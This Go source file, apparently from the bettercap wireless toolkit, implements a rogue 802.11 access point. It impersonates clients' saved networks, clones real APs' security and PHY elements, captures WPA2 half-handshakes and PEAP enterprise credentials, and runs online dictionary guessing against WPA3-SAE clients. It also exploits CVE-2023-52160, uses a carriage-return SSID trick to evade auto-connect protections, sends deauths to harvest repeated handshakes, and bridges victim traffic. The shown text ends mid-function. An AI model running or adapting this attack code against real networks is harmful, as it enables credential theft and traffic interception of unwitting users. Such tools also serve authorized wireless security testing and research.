// Package rogue implements a self-contained KARMA/MANA style rogue access
// point over raw 802.11 frames: it answers probe requests (tracking
// per-client preferred network lists), accepts authentications and
// associations, captures WPA2 half-handshakes and WPA2-Enterprise
// credentials (evil twin / WPE style), and bridges open-network client
// traffic.
package rogue

import (
	"bytes"
	"crypto/rand"
	"crypto/tls"
	"crypto/x509"
	"encoding/pem"

	"net"
	"os"
	"sort"
	"strings"
	"sync"
	"sync/atomic"
	"time"

	"github.com/bettercap/bettercap/v2/modules/wifi/wpa"
	"github.com/bettercap/bettercap/v2/network"
	"github.com/bettercap/bettercap/v2/packets"
	bctls "github.com/bettercap/bettercap/v2/tls"

	"github.com/gopacket/gopacket"
	"github.com/gopacket/gopacket/layers"
)

// Encryption identifies what the rogue AP advertises.
type Encryption int

const (
	// maxTrackedClients bounds the per-MAC state tables (clients, PNLs):
	// attacker-controlled MACs would otherwise grow them indefinitely.
	maxTrackedClients = 256
	// maxClientSSIDs bounds one client's probe history.
	maxClientSSIDs = 32
)

const (
	// EncryptionOpen: open network, client traffic is bridged.
	EncryptionOpen Encryption = iota
	// EncryptionWPA2: WPA2-PSK network, M1 is sent to capture the client's
	// M2 (half-handshake).
	EncryptionWPA2
	// EncryptionWPA2Enterprise: WPA2-Enterprise (802.1X) network, a PEAP
	// server captures inner EAP credentials (GTC passwords, MSCHAPv2 hashes).
	EncryptionWPA2Enterprise
	// EncryptionWPA3: WPA3 transition network (SAE + PSK AKMs): SAE commits
	// are answered (each confirm verifies one password guess, the online
	// dictionary attack), open-authenticating clients get the WPA2 flow.
	EncryptionWPA3
	// EncryptionWPA3Only: WPA3-only network (SAE AKM only).
	EncryptionWPA3Only
	// EncryptionOWE: Opportunistic Wireless Encryption (Enhanced Open): an
	// unauthenticated Diffie-Hellman at association, then regular CCMP.
	EncryptionOWE
)

func (e Encryption) String() string {
	switch e {
	case EncryptionWPA2:
		return "WPA2"
	case EncryptionWPA2Enterprise:
		return "WPA2-ENTERPRISE"
	case EncryptionWPA3:
		return "WPA3-TRANSITION"
	case EncryptionWPA3Only:
		return "WPA3-ONLY"
	case EncryptionOWE:
		return "OWE"
	}
	return "OPEN"
}

// Transport abstracts the raw frame channel the AP talks over.
type Transport interface {
	Send([]byte) error
	// SendBestEffort transmits a frame that may be dropped under pressure
	// (beacons, probe responses): no retries, so they never stall critical
	// frames behind them.
	SendBestEffort([]byte) error
	Frames() <-chan gopacket.Packet
}

// Config holds the rogue AP configuration.
type Config struct {
	SSID       string
	BSSID      net.HardwareAddr
	Channel    int
	Encryption Encryption
	// Karma: answer any directed probe and track per-client PNLs.
	Karma bool
	// Loud: answer broadcast probes with the global PNL.
	Loud bool
	// Hidden: also emit a blank-SSID beacon (triggers iOS hidden network probing).
	Hidden bool
	// Password: when set in WPA2 mode, run a full authenticator (complete the
	// 4-way handshake and encrypt the data path) instead of only capturing
	// the half handshake.
	Password string
	// CertFile/KeyFile: when set in enterprise mode, the PEAP server
	// certificate is loaded from (or generated and persisted to) these paths,
	// so clients that trusted it once keep trusting it across restarts.
	CertFile string
	KeyFile  string
	// CertCN: common name of the generated PEAP server certificate (realistic
	// names raise the odds of trust-on-first-use approval).
	CertCN string
	// TLVBypass: acknowledge enterprise authentications right after the TLS
	// handshake, without any phase 2 (CVE-2023-52160): vulnerable clients
	// (wpa_supplicant <= 2.10 without certificate validation) complete the
	// 4-way handshake with tunnel-derived keys and get a working connection.
	TLVBypass bool
	// WPA3TDI: include the Transition Disable KDE in message 3 of completed
	// WPA3 handshakes, locking transition clients out of WPA2 for the SSID.
	WPA3TDI bool
	// SAEPasswords: wordlist for the online dictionary attack against SAE
	// clients (one guess per commit/confirm exchange; empty = only the
	// configured Password is tried).
	SAEPasswords []string
	// SoftDeauth: kick capture-mode clients off with a reason-5 (AP busy)
	// deauth after each captured M2, so they re-associate and offer another
	// one without accruing wrong-password penalties (Android excludes
	// AP-sent reason 5 from that marking).
	SoftDeauth bool
	// ModernPhy: clone the real APs' PHY capabilities (HT/VHT/HE) and
	// advertise zero load, so twins score like the originals in client
	// scan-selection; conservative HT capabilities are synthesized when the
	// real network was never seen.
	ModernPhy bool
	// Pool: extra SSIDs to impersonate, beaconed at full rate (learned SSIDs
	// are rotated more slowly in loud mode).
	Pool []string
	// PoolCreds gives WPA2-PSK personas to specific pool/learned SSIDs: they
	// are advertised as WPA2 and clients complete the full 4-way handshake
	// with the configured password (e.g. "Tesla Guest":"abcd123456").
	PoolCreds map[string]string
	// ESSIDStrip appends a carriage return to impersonated SSIDs: it renders
	// identically in scan lists but is a different profile to the client,
	// defeating the "security settings changed" auto-connect block (Windows).
	ESSIDStrip bool
	// OWETransition: the open base SSID advertises an OWE companion BSS (same
	// BSSID, SSID OWESSID): OWE-capable clients with the open network saved
	// upgrade to an encrypted link we can still read (we hold the DH key).
	OWETransition bool
	// OWESSID is the companion SSID name (defaults to SSID + "-OWE").
	OWESSID string
	// Passpoint: advertise 802.11u interworking / Hotspot 2.0 on the
	// enterprise persona (interworking, roaming consortium and HS2.0
	// indication elements) and answer pre-association GAS/ANQP queries.
	// Passpoint-capable clients (Android Passpoint profiles, OpenRoaming,
	// eduroam, carrier offload) auto-join when the advertised OIs/realms
	// match their credentials; the others still leak their global
	// (non-randomized) MAC in the queries.
	Passpoint bool
	// PasspointOIs: roaming consortium OIs (3-byte OUI or 5-byte OUI-36).
	PasspointOIs [][]byte
	// PasspointRealms: NAI realms advertised via ANQP.
	PasspointRealms []string
	// PasspointDomains: domain names (home FQDNs) advertised via ANQP.
	PasspointDomains []string
	// PasspointMCCMNC: MCC+MNC (5 or 6 digits) for the 3GPP cellular
	// network ANQP element (SIM/IMSI-based Passpoint bait); empty = do not
	// answer 3GPP queries.
	PasspointMCCMNC string
	// Filter optionally restricts which clients and SSIDs the rogue
	// interacts with (nil = everything).
	Filter *Filter

	Log func(format string, args ...any)

	// OnAssociation is called when a client completes association.
	OnAssociation func(client net.HardwareAddr, ssid string)
	// OnHandshake is called with the captured M1/M2 packets of a WPA2
	// half-handshake.
	OnHandshake func(client net.HardwareAddr, m1, m2 gopacket.Packet)
	// OnCred is called with captured enterprise credentials.
	OnCred func(cred CredEvent)
	// OnWPA3 is called when an SAE client completes the exchange with a
	// password from the wordlist (or the configured one): the password of
	// the network is known from then on.
	OnWPA3 func(client net.HardwareAddr, password string)
	// OnIdentity is called with the EAP identity responses of enterprise
	// clients (the outer one is sent in cleartext, before any TLS trust
	// decision); inner is true for the tunneled identity.
	OnIdentity func(client net.HardwareAddr, identity string, inner bool)
	// OnBypass is called when an enterprise client accepts the TLV bypass
	// (CVE-2023-52160) and is given a working connection.
	OnBypass func(client net.HardwareAddr, ssid string)
	// OnClientData is called with the ethernet payload of data frames from
	// associated clients (open mode).
	OnClientData func(client net.HardwareAddr, eth []byte)
	// SendToClient is used by the bridge to push ethernet payloads to a
	// client; it is set to ap.sendToClient by Start.
	SendToClient func(client net.HardwareAddr, eth []byte)
	// OnLease is called when the DHCP server gives a lease to a client.
	OnLease func(client net.HardwareAddr, ip net.IP)
	// OnPasspointQuery is called when a client sends a pre-association GAS
	// Initial Request, with the ANQP info IDs it asked for: this is where
	// Windows/Linux clients leak their global (non-randomized) MAC.
	OnPasspointQuery func(client net.HardwareAddr, infoIDs []uint16)
	// DHCP, when set, enables the built-in DHCP server answering directly
	// over the air (open mode).
	DHCP *DHCPConfig
}

type clientState struct {
	mac    net.HardwareAddr
	ssid   string
	enc    Encryption // posture this client associated with (karma per-SSID)
	aid    uint16
	auth   bool
	assoc  bool
	lastM1 time.Time
	replay uint64
	anonce []byte
	m1     gopacket.Packet
	// M1 retransmission bookkeeping: m1Gen identifies the current attempt
	// (a re-association bumps it, retiring the previous goroutine), gotM2
	// stops the resends once the client answered
	m1Gen   int
	gotM2   bool
	lastAct time.Time
	// assocAt: when the current association started (engagement windowing)
	assocAt time.Time
	w2      *wpa2State
	eap     *eapClient
	// SAE state: the in-flight exchange, whether it concluded (the next
	// commit starts a new attempt), its password and the wordlist position
	sae         *wpa.SAEServer
	saeDone     bool
	saePassword string
	saeTried    int
	// fp is a coarse client family fingerprint from its association IEs
	fp string
	// pmf: the client negotiated 802.11w management frame protection (both
	// sides advertised MFPC) — message 3 must carry the IGTK KDE
	pmf bool
	// akm: the AKM suite type (00-0F-AC:x) the client selected in its
	// (re)association request — 6 (PSK-SHA256) needs the SHA-256 4-way
	// flavor, 0 means unknown (plain PSK assumed)
	akm      uint8
	asleep   bool
	queue    [][]byte  // frames pending while the client sleeps
	lastSoft time.Time // last post-capture soft deauth (rate limit)
	rxBytes  uint64
	txBytes  uint64
}

// RogueAP is a rogue access point speaking raw 802.11 frames.
type RogueAP struct {
	cfg Config
	tx  Transport

	seq     uint16
	channel atomic.Int32

	mu      sync.RWMutex
	clients map[string]*clientState
	// per-client preferred network lists: mac -> ssid -> last seen
	pnl map[string]map[string]time.Time
	// global PNL: ssid -> last seen
	globalPnl map[string]time.Time
	// security posture learned per SSID (from real AP beacons): WPA2 networks
	// are answered as WPA2, so their clients proceed to the handshake instead
	// of ignoring an open impersonation
	security map[string]Encryption
	// the exact RSN information element cloned per SSID, so impersonated
	// networks are indistinguishable from the real ones
	secIE map[string][]byte
	// recently probed SSIDs are beaconed at full rate for a while, so passive
	// scanners see them too
	hotSSIDs map[string]time.Time
	// PHY capability IEs cloned from real APs' beacons per SSID (sanitized)
	phyIE map[string][]byte
	// the real APs' RSN capabilities per SSID (also tracked for the base
	// SSID: it describes the network, not our persona)
	realCaps map[string]uint16
	// probe response rate limiting: the per-client PNL timestamps double as
	// last-seen markers (see learnSSID/handleProbeRequest)
	nextAID uint16
	// bait is the currently armed one-shot custom probe response (see bait.go)
	bait *baitRequest

	running bool
	done    chan struct{}
	wg      sync.WaitGroup

	dhcp  *DHCPServer
	gtk   []byte // group temporal key, WPA2 full authenticator
	gtkPN uint64
	igtk  []byte // group integrity key, sent in M3 when PMF is negotiated

	eapCert tls.Certificate // self-signed PEAP server certificate
	// recently captured enterprise credentials: client|user -> when (dedup)
	credSeen map[string]time.Time
}

// New creates a rogue AP with the given configuration and transport.
// An empty SSID is allowed: there is no base identity then, only the
// attraction set (karma/loud/pool/learned SSIDs) is served.
func New(cfg Config, tx Transport) *RogueAP {
	if cfg.OWETransition && cfg.OWESSID == "" {
		cfg.OWESSID = cfg.SSID + "-OWE"
	}
	ap := &RogueAP{
		cfg:       cfg,
		tx:        tx,
		clients:   make(map[string]*clientState),
		pnl:       make(map[string]map[string]time.Time),
		globalPnl: make(map[string]time.Time),
		security:  make(map[string]Encryption),
		secIE:     make(map[string][]byte),
		realCaps:  make(map[string]uint16),
		hotSSIDs:  make(map[string]time.Time),
		phyIE:     make(map[string][]byte),
		credSeen:  make(map[string]time.Time),
		nextAID:   0xc001,
		done:      make(chan struct{}),
	}
	ap.channel.Store(int32(cfg.Channel))
	return ap
}

// BSSID returns the AP's address.
func (ap *RogueAP) BSSID() net.HardwareAddr { return ap.cfg.BSSID }

// BaseSSID returns the configured base SSID (may be empty).
func (ap *RogueAP) BaseSSID() string { return ap.cfg.SSID }

// Channel returns the AP's current channel.
func (ap *RogueAP) Channel() int { return int(ap.channel.Load()) }

// SetChannel updates the channel used by beacons, probe responses and
// neighbor reports after the radio has been retuned.
func (ap *RogueAP) SetChannel(channel int) { ap.channel.Store(int32(channel)) }

// Encryption returns what the AP advertises.
func (ap *RogueAP) Encryption() string { return ap.cfg.Encryption.String() }

// SSIDInfo is a snapshot of one SSID the rogue AP is advertising or
// impersonating, for display purposes.
type SSIDInfo struct {
	SSID       string
	Encryption string
	// Source is "base", "owe", "pool" or "learned" (probed/preferred).
	Source  string
	Hot     bool
	Clients int
}

// SSIDs returns a sorted snapshot of every SSID the rogue AP knows about:
// the base identity, the OWE companion, pool SSIDs and the ones learned from
// probe requests (global and per-client preferred network lists).
func (ap *RogueAP) SSIDs() []SSIDInfo {
	type entry struct {
		source  string
		hot     bool
		clients int
	}
	entries := make(map[string]*entry)
	add := func(ssid, source string) {
		if ssid == "" {
			return
		}
		// keep the most specific origin: base/owe/pool configured identities
		// win over the learned ones
		if existing, found := entries[ssid]; found {
			if source == "base" || source == "owe" || source == "pool" {
				existing.source = source
			}
			return
		}
		entries[ssid] = &entry{source: source}
	}

	ap.mu.Lock()
	add(ap.cfg.SSID, "base")
	if ap.cfg.OWETransition {
		add(ap.cfg.OWESSID, "owe")
	}
	for _, pooled := range ap.cfg.Pool {
		add(pooled, "pool")
	}
	for ssid := range ap.globalPnl {
		add(ssid, "learned")
	}
	for _, pnl := range ap.pnl {
		for ssid := range pnl {
			add(ssid, "learned")
		}
	}
	now := time.Now()
	for ssid, until := range ap.hotSSIDs {
		if now.Before(until) {
			if e, found := entries[ssid]; found {
				e.hot = true
			}
		}
	}
	for _, cl := range ap.clients {
		if !cl.assoc {
			continue
		}
		ssid := cl.ssid
		if ssid == "" {
			ssid = ap.cfg.SSID
		}
		if e, found := entries[ssid]; found {
			e.clients++
		}
	}
	ap.mu.Unlock()

	out := make([]SSIDInfo, 0, len(entries))
	for ssid, e := range entries {
		out = append(out, SSIDInfo{
			SSID:       ssid,
			Encryption: ap.securityFor(ssid).String(),
			Source:     e.source,
			Hot:        e.hot,
			Clients:    e.clients,
		})
	}
	sort.Slice(out, func(i, j int) bool {
		// base identity first, then alphabetical
		if (out[i].Source == "base") != (out[j].Source == "base") {
			return out[i].Source == "base"
		}
		return out[i].SSID < out[j].SSID
	})
	return out
}

// SSIDFor returns the SSID the given client associated to (or the base one).
func (ap *RogueAP) SSIDFor(client net.HardwareAddr) string {
	ap.mu.RLock()
	defer ap.mu.RUnlock()
	if cl, ok := ap.clients[client.String()]; ok && cl.ssid != "" {
		return cl.ssid
	}
	return ap.cfg.SSID
}

// FamilyFor returns the association-IE fingerprint of the given client
// ("apple", "passpoint-capable", "legacy/iot", "generic"), or "" when the
// client is unknown.
func (ap *RogueAP) FamilyFor(client net.HardwareAddr) string {
	ap.mu.RLock()
	defer ap.mu.RUnlock()
	if cl, ok := ap.clients[client.String()]; ok {
		return cl.fp
	}
	return ""
}

// ClientInfo is a snapshot of a rogue client for display purposes.
type ClientInfo struct {
	MAC      string
	SSID     string
	AID      uint16
	IP       string
	RxBytes  uint64
	TxBytes  uint64
	Asleep   bool
	Family   string
	LastSeen time.Time
}

// Clients returns the snapshot of all clients known to the rogue AP.
func (ap *RogueAP) Clients() []ClientInfo {
	ap.mu.RLock()
	defer ap.mu.RUnlock()
	out := make([]ClientInfo, 0, len(ap.clients))
	for _, cl := range ap.clients {
		if !cl.assoc {
			continue
		}
		info := ClientInfo{
			MAC:      cl.mac.String(),
			SSID:     cl.ssid,
			AID:      cl.aid,
			RxBytes:  cl.rxBytes,
			TxBytes:  cl.txBytes,
			Asleep:   cl.asleep,
			Family:   cl.fp,
			LastSeen: cl.lastAct,
		}
		if ap.dhcp != nil {
			if ip := ap.dhcp.LeaseFor(cl.mac); ip != nil {
				info.IP = ip.String()
			}
		}
		out = append(out, info)
	}
	// stable presentation: always sort by client hardware address
	sort.Slice(out, func(i, j int) bool { return out[i].MAC < out[j].MAC })
	return out
}

// SendToClient returns the bridge callback to push ethernet frames to clients.
func (ap *RogueAP) SendToClient() func(net.HardwareAddr, []byte) { return ap.cfg.SendToClient }

// securityFor returns the encryption posture to use for the given SSID: the
// configured one for the base SSID, the learned one for karma SSIDs (from
// the real network's beacons when seen), defaulting to the base setting.
func (ap *RogueAP) securityFor(ssid string) Encryption {
	if ssid == ap.cfg.SSID {
		return ap.cfg.Encryption
	}
	// the OWE transition companion is always the OWE persona
	if ap.cfg.OWETransition && ssid == ap.cfg.OWESSID {
		return EncryptionOWE
	}
	ap.mu.RLock()
	defer ap.mu.RUnlock()
	// pool SSIDs with configured credentials are WPA2 personas
	if _, hasCreds := ap.cfg.PoolCreds[ssid]; hasCreds {
		return EncryptionWPA2
	}
	if enc, found := ap.security[ssid]; found {
		return enc
	}
	return ap.cfg.Encryption
}

// passwordFor returns the WPA2 password to serve the given SSID with: the
// configured one for the base SSID, the per-SSID pool credentials otherwise.
func (ap *RogueAP) passwordFor(ssid string) string {
	if ssid == ap.cfg.SSID {
		return ap.cfg.Password
	}
	return ap.cfg.PoolCreds[ssid]
}

// displaySSID maps an internal SSID to the advertised one: with ESSID
// stripping enabled, impersonated SSIDs (not the base one) get a trailing
// carriage return. The OWE companion is exempt: clients probe for its exact
// name.
func (ap *RogueAP) displaySSID(ssid string) string {
	if ap.cfg.ESSIDStrip && ssid != "" && ssid != ap.cfg.SSID && ssid != ap.cfg.OWESSID {
		return ssid + "\r"
	}
	return ssid
}

// canonicalSSID maps an association-request SSID back to the internal one
// (the inverse of displaySSID).
func (ap *RogueAP) canonicalSSID(ssid string) string {
	if ap.cfg.ESSIDStrip && strings.HasSuffix(ssid, "\r") {
		return ssid[:len(ssid)-1]
	}
	return ssid
}

// LearnSecurity records the security posture of a network seen on the air.
func (ap *RogueAP) LearnSecurity(ssid string, enc Encryption) {
	if ssid == "" || ssid == ap.cfg.SSID {
		return
	}
	ap.mu.Lock()
	defer ap.mu.Unlock()
	ap.security[ssid] = enc
}

// LearnSecurityIE records the exact RSN information element of a network seen
// on the air, for faithful impersonation. The 802.11w capability bits are
// kept verbatim: clients whose profile escalated to PMF-required (because
// the real AP mandates it) skip twins that lack MFPC, so advertising the
// same posture is what lets them select us — the 4-way handshake completes
// with the IGTK KDE, and PMF never protects the frames we care to forge
// (beacons) or need to receive. Stored for the base SSID too: it feeds the
// CSA floods' realism and the PMF steering decision.
func (ap *RogueAP) LearnSecurityIE(ssid string, ie []byte) {
	if ssid == "" || len(ie) == 0 {
		return
	}
	ap.mu.Lock()
	defer ap.mu.Unlock()
	ap.secIE[ssid] = ie
}

// maxHotSSIDs bounds the full-rate beacon burst set (30s per probed SSID).
const maxHotSSIDs = 32

// markHot flags an SSID for temporary full-rate beaconing.
func (ap *RogueAP) markHot(ssid string) {
	if ssid == "" || ssid == ap.cfg.SSID {
		return
	}
	ap.mu.Lock()
	defer ap.mu.Unlock()
	if _, known := ap.hotSSIDs[ssid]; !known && len(ap.hotSSIDs) >= maxHotSSIDs {
		// evict the one expiring first
		oldest := ""
		var soonest time.Time
		for s, until := range ap.hotSSIDs {
			if oldest == "" || until.Before(soonest) {
				oldest, soonest = s, until
			}
		}
		delete(ap.hotSSIDs, oldest)
	}
	ap.hotSSIDs[ssid] = time.Now().Add(30 * time.Second)
}

// hotList returns the SSIDs currently in the beacon burst set, pruning the
// expired ones; capped to the few most recent to bound the TX load. SSIDs
// with associated clients are always included: clients judge the link by
// beacon continuity, and the pool-rotation cadence (seconds between
// beacons) makes strict clients (iOS) declare the network dead and bail
// seconds after associating.
func (ap *RogueAP) hotList() []string {
	ap.mu.Lock()
	defer ap.mu.Unlock()
	out := make([]string, 0, len(ap.hotSSIDs))
	now := time.Now()
	for ssid, until := range ap.hotSSIDs {
		if now.After(until) {
			delete(ap.hotSSIDs, ssid)
		} else {
			out = append(out, ssid)
		}
	}
	sort.Slice(out, func(i, j int) bool { return ap.hotSSIDs[out[i]].After(ap.hotSSIDs[out[j]]) })
	if len(out) > 4 {
		out = out[:4]
	}

	seen := make(map[string]bool, len(out))
	for _, ssid := range out {
		seen[ssid] = true
	}
	var occupied []string
	for _, cl := range ap.clients {
		if cl.assoc && cl.ssid != "" && !seen[cl.ssid] {
			seen[cl.ssid] = true
			occupied = append(occupied, cl.ssid)
		}
	}
	sort.Strings(occupied)
	return append(out, occupied...)
}

// ClonedRSNIE returns the RSN information element cloned from the real
// network's beacons, or nil when never seen.
func (ap *RogueAP) ClonedRSNIE(ssid string) []byte {
	return ap.clonedIE(ssid)
}

// PMFCapableESSID reports whether the real network we impersonate advertises
// 802.11w capability (MFPC): clients may negotiate PMF with it, and then our
// unprotected deauth/BTM frames addressed to them are dropped — steering
// those clients needs CSA beacons (never protected).
func (ap *RogueAP) PMFCapableESSID(ssid string) bool {
	ap.mu.RLock()
	caps, ok := ap.realCaps[ssid]
	ap.mu.RUnlock()
	return ok && caps&0x0080 != 0
}

// ProbedSSIDs returns a snapshot of the global learned PNL: SSIDs that
// nearby clients directed-probe for, i.e. their saved networks.
func (ap *RogueAP) ProbedSSIDs() []string {
	return ap.globalSSIDs()
}

// LastSeen returns when the given client last did anything with us (auth,
// assoc, data) and whether we know it at all.
func (ap *RogueAP) LastSeen(client net.HardwareAddr) (time.Time, bool) {
	ap.mu.RLock()
	defer ap.mu.RUnlock()
	if cl, ok := ap.clients[client.String()]; ok {
		return cl.lastAct, true
	}
	return time.Time{}, false
}

// ClientActiveSince reports whether the given client engaged with us after
// the given time (steering bursts check it to stop eating handshakes).
func (ap *RogueAP) ClientActiveSince(client net.HardwareAddr, t time.Time) bool {
	ap.mu.RLock()
	defer ap.mu.RUnlock()
	if cl, ok := ap.clients[client.String()]; ok {
		return cl.lastAct.After(t)
	}
	return false
}

// AnyClientActiveForSSID reports whether any client of the given SSID engaged
// with us after the given time (for AP-wide CSA floods).
func (ap *RogueAP) AnyClientActiveForSSID(ssid string, t time.Time) bool {
	ap.mu.RLock()
	defer ap.mu.RUnlock()
	for _, cl := range ap.clients {
		if cl.ssid == ssid && cl.lastAct.After(t) {
			return true
		}
	}
	return false
}

// AnyClientEngaging reports whether any client is in a fragile window:
// just associated (auth/assoc/M1 startup, a few seconds), mid 4-way
// handshake, or still waiting for its DHCP lease. Channel-moving bursts
// check this — leaving the home channel in those windows eats the frames
// that make the client stay. Settled clients (leased, or open with no DHCP)
// passing traffic do not block: their frames retry. Capture-mode clients
// (w2 == nil, M2 soft-deauth loop) don't either: they re-attempt forever by
// design.
func (ap *RogueAP) AnyClientEngaging(window time.Duration) bool {
	ap.mu.RLock()
	defer ap.mu.RUnlock()
	for _, cl := range ap.clients {
		if !cl.assoc && !cl.auth {
			continue
		}
		if time.Since(cl.lastAct) >= window {
			continue
		}
		// authenticated but not associated yet: the association exchange is
		// as fragile as the handshake (bounded: clients stuck in auth loops
		// must not stall steering forever)
		if !cl.assoc {
			if time.Since(cl.lastAct) < 3*time.Second {
				return true
			}
			continue
		}
		if time.Since(cl.assocAt) < 4*time.Second {
			return true
		}
		if cl.w2 != nil && !cl.w2.installed {
			return true
		}
		// no lease yet: the client is mid ARP-detect/DHCP, the exact frames
		// that decide whether it stays (bounded so static-IP clients can not
		// stall steering forever). Full data-path clients only: capture-mode
		// ones (no keys, M2 soft-deauth loop) never DHCP by design — with
		// chatty ones around, steering would be suppressed permanently.
		dataClient := cl.enc == EncryptionOpen || (cl.w2 != nil && cl.w2.installed)
		if ap.dhcp != nil && dataClient && time.Since(cl.assocAt) < 30*time.Second && ap.dhcp.LeaseFor(cl.mac) == nil {
			return true
		}
	}
	return false
}

// AnyDataClientActive reports whether any associated client with a real data
// path (open network, or completed 4-way) exchanged frames within the window.
// Unlike AnyClientEngaging this covers SETTLED clients too: a steering flood
// moves the phy off the home channel, our beacons vanish for up to seconds,
// and iOS reads that as a dead link — disconnecting and reconnecting in a
// loop. A client in hand beats a hypothetical one: attraction pauses while
// anyone is actually using the rogue. MAC randomization is irrelevant here,
// the check rides live association state only.
func (ap *RogueAP) AnyDataClientActive(window time.Duration) bool {
	ap.mu.RLock()
	defer ap.mu.RUnlock()
	for _, cl := range ap.clients {
		if !cl.assoc || time.Since(cl.lastAct) >= window {
			continue
		}
		if cl.enc == EncryptionOpen || (cl.w2 != nil && cl.w2.installed) {
			return true
		}
	}
	return false
}

// BoostSSID flags an SSID for full-rate beaconing (steering targets must be
// visible to scanning clients immediately).
func (ap *RogueAP) BoostSSID(ssid string) {
	ap.markHot(ssid)
}

// SeedSSID adds an SSID to the global impersonation pool (manual pool
// entries and recon results).
func (ap *RogueAP) SeedSSID(ssid string) {
	if ssid == "" || ssid == ap.cfg.SSID {
		return
	}
	ap.mu.Lock()
	defer ap.mu.Unlock()
	ap.globalPnl[ssid] = time.Now()
	// beacons can flood unique SSIDs too: keep the table bounded
	ap.evictGlobalLocked(time.Now())
}

func (ap *RogueAP) debug(format string, args ...any) {
	if ap.cfg.Log != nil {
		ap.cfg.Log(format, args...)
	}
}

func (ap *RogueAP) nextSeq() uint16 {
	ap.seq++
	return ap.seq
}

func (ap *RogueAP) send(err error, frame []byte) error {
	if err != nil {
		return err
	}
	return ap.tx.Send(frame)
}

// sendBestEffort transmits a disposable frame (beacon, probe response): a
// single attempt, so periodic frames never stall critical ones behind EAGAIN
// retries.
func (ap *RogueAP) sendBestEffort(err error, frame []byte) error {
	if err != nil {
		return err
	}
	return ap.tx.SendBestEffort(frame)
}

// Start begins serving the rogue AP.
func (ap *RogueAP) Start() {
	ap.mu.Lock()
	ap.running = true
	// the group temporal key is needed by every full data path: the WPA2
	// authenticator, enterprise when the TLV bypass lets clients complete the
	// 4-way handshake, WPA3 with a known password, and credentialed pool SSIDs
	needGTK := (ap.cfg.Encryption == EncryptionWPA2 && ap.cfg.Password != "") ||
		(ap.cfg.Encryption == EncryptionWPA2Enterprise && ap.cfg.TLVBypass) ||
		((ap.cfg.Encryption == EncryptionWPA3 || ap.cfg.Encryption == EncryptionWPA3Only) && ap.cfg.Password != "") ||
		ap.cfg.Encryption == EncryptionOWE ||
		len(ap.cfg.PoolCreds) > 0
	if needGTK {
		// random group temporal key for the full authenticator
		ap.gtk = make([]byte, 16)
		if _, err := rand.Read(ap.gtk); err != nil {
			ap.debug("could not generate the GTK: %v", err)
			ap.gtk = nil
		}
		// and its integrity counterpart for PMF-negotiated clients
		ap.igtk = make([]byte, 16)
		if _, err := rand.Read(ap.igtk); err != nil {
			ap.debug("could not generate the IGTK: %v", err)
			ap.igtk = nil
		}
	}
	if ap.cfg.Encryption == EncryptionWPA2Enterprise {
		// self-signed certificate for the PEAP server: reuse the persisted
		// one when configured, otherwise generate (and optionally persist)
		if ap.cfg.CertFile != "" && ap.cfg.KeyFile != "" {
			if cert, err := tls.LoadX509KeyPair(ap.cfg.CertFile, ap.cfg.KeyFile); err == nil {
				ap.eapCert = cert
			}
		}
		if ap.eapCert.Certificate == nil {
			cfg := bctls.DefaultLegitConfig
			cfg.Bits = 2048
			if ap.cfg.CertCN != "" {
				cfg.CommonName = ap.cfg.CertCN
			}
			key, crtDER, err := bctls.CreateCertificate(cfg, false)
			if err != nil {
				ap.debug("could not generate the PEAP certificate: %v", err)
			} else {
				keyPEM := pem.EncodeToMemory(&pem.Block{Type: "RSA PRIVATE KEY", Bytes: x509.MarshalPKCS1PrivateKey(key)})
				crtPEM := pem.EncodeToMemory(&pem.Block{Type: "CERTIFICATE", Bytes: crtDER})
				if cert, err := tls.X509KeyPair(crtPEM, keyPEM); err != nil {
					ap.debug("could not load the PEAP certificate: %v", err)
				} else {
					ap.eapCert = cert
				}
				if ap.cfg.CertFile != "" && ap.cfg.KeyFile != "" {
					if err := os.WriteFile(ap.cfg.CertFile, crtPEM, 0644); err != nil {
						ap.debug("could not persist the PEAP certificate: %v", err)
					}
					if err := os.WriteFile(ap.cfg.KeyFile, keyPEM, 0600); err != nil {
						ap.debug("could not persist the PEAP key: %v", err)
					}
				}
			}
		}
	}
	ap.mu.Unlock()

	ap.cfg.SendToClient = ap.sendToClient
	if ap.cfg.DHCP != nil {
		ap.dhcp = NewDHCPServer(*ap.cfg.DHCP)
	}

	ap.wg.Add(2)
	go ap.beaconLoop()
	go ap.frameLoop()
}

// Stop terminates the rogue AP.
func (ap *RogueAP) Stop() {
	ap.mu.Lock()
	ap.running = false
	ap.bait = nil
	// unblock the PEAP/TLS goroutines (they wait on connection reads) so the
	// wait below also covers them
	for _, cl := range ap.clients {
		if cl.eap != nil {
			cl.eap.close()
		}
	}
	ap.mu.Unlock()
	close(ap.done)
	ap.wg.Wait()
}

func (ap *RogueAP) isRunning() bool {
	ap.mu.RLock()
	defer ap.mu.RUnlock()
	return ap.running
}

func (ap *RogueAP) frameLoop() {
	defer ap.wg.Done()
	for {
		select {
		case <-ap.done:
			return
		case pkt, ok := <-ap.tx.Frames():
			if !ok {
				return
			}
			ap.handlePacket(pkt)
		}
	}
}

func (ap *RogueAP) handlePacket(pkt gopacket.Packet) {
	ok, _, dot11 := packets.Dot11Parse(pkt)
	if !ok {
		return
	}

	// we only care about frames addressed to us
	if !bytes.Equal(dot11.Address1, ap.cfg.BSSID) && !bytes.Equal(dot11.Address1, network.BroadcastHw) {
		return
	}

	// track the power management state of known clients and flush pending
	// frames when they wake up
	if dot11.Address2 != nil {
		ap.mu.RLock()
		cl, known := ap.clients[dot11.Address2.String()]
		ap.mu.RUnlock()
		if known && ap.noteClientActivity(cl, dot11.Flags) {
			ap.flushQueued(cl)
		}
	}

	switch dot11.Type {
	case layers.Dot11TypeCtrlPowersavePoll:
		// a sleeping client is polling us: deliver one pending frame
		ap.mu.RLock()
		cl, known := ap.clients[dot11.Address2.String()]
		ap.mu.RUnlock()
		if known {
			if raw := ap.popQueued(cl); raw != nil {
				if err := ap.tx.Send(raw); err != nil {
					ap.debug("could not answer PS-Poll from %s: %v", cl.mac, err)
				} else {
					ap.mu.Lock()
					cl.txBytes += uint64(len(raw))
					ap.mu.Unlock()
				}
			}
		}
	case layers.Dot11TypeMgmtAssociationReq, layers.Dot11TypeMgmtReassociationReq:
		// reassociation matters: a client roaming to what it believes is the
		// same ESS (our twin/clone) reassociates instead of associating —
		// iOS does exactly this, and dropping these loses the client
		ap.handleAssociationRequest(pkt, dot11)
	case layers.Dot11TypeMgmtBeacon:
		ap.handleBeacon(pkt, dot11)
	case layers.Dot11TypeMgmtProbeReq:
		ap.handleProbeRequest(pkt, dot11)
	case layers.Dot11TypeMgmtAuthentication:
		ap.handleAuthentication(pkt, dot11)
